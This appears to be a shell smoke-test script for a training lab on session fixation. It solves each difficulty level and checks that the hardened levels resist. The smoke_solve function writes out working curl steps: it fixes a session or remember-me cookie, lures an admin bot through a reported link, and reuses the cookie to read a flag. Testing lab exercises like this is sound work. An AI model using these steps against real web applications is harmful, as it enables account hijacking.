# Smoke test for lab 02 (session fixation). Sourced by labs/smoke-test.sh.
# low/medium/high are all solvable; `impossible` is the secure reference (no flag).
#   low    — fix SESSIONID via ?SESSIONID= on any page
#   medium — fix SESSIONID via the /welcome sink
#   high   — SESSIONID regenerates, but the un-rotated remember token (RMEMBER) is
#            minted from the fixed session → hijack via the persistent cookie
#   impossible — random remember token bound to the user → nothing to fix
#
# The app is now a React SPA on a Fastify JSON API. The sink still fires on the HTML
# navigations (GET / and GET /welcome); the admin bot is triggered via POST
# /api/report; the flag is read from GET /api/session while riding the fixed cookie.
SMOKE_CASES="low:flag medium:flag high:flag impossible:noflag"

smoke_solve() { # base_url level
  local B="$1" level="$2" tok='smoketoken123' link
  if [ "$level" = "low" ]; then link="$B/?SESSIONID=$tok"; else link="$B/welcome?SESSIONID=$tok"; fi
  # attacker seeds their own cookie via the sink (SESSIONID), then reports the link
  curl -s -o /dev/null "$link"
  curl -s -o /dev/null --data-urlencode "url=$link" "$B/api/report"  # admin bot visits + logs in (remember me)
  # ride whichever mechanism is vulnerable: fixed SESSIONID (low/med) or fixed RMEMBER (high)
  curl -s -b "SESSIONID=$tok; RMEMBER=$tok" "$B/api/session" | grep -oE 'FLAG\{[^}]+\}'
}

# Negatives: prove each defense actually holds.
#   medium — the low trick (fixing via "/" instead of the /welcome sink) must fail.
#   high   — riding the fixed SESSIONID alone (no RMEMBER) must fail: it's regenerated.
SMOKE_NEG="medium high"
smoke_block() { # base_url level
  local B="$1" level="$2" tok='negtok999'
  if [ "$level" = "medium" ]; then
    # home page is NOT a sink on medium → the bot logs in on a fresh session, not ours
    curl -s -o /dev/null --data-urlencode "url=$B/?SESSIONID=$tok" "$B/api/report"
    curl -s -b "SESSIONID=$tok; RMEMBER=$tok" "$B/api/session" | grep -oE 'FLAG\{[^}]+\}'
  else
    # high: fix via the sink, but ride ONLY the (regenerated) SESSIONID — must be dead
    curl -s -o /dev/null "$B/welcome?SESSIONID=$tok"
    curl -s -o /dev/null --data-urlencode "url=$B/welcome?SESSIONID=$tok" "$B/api/report"
    curl -s -b "SESSIONID=$tok" "$B/api/session" | grep -oE 'FLAG\{[^}]+\}'
  fi
}
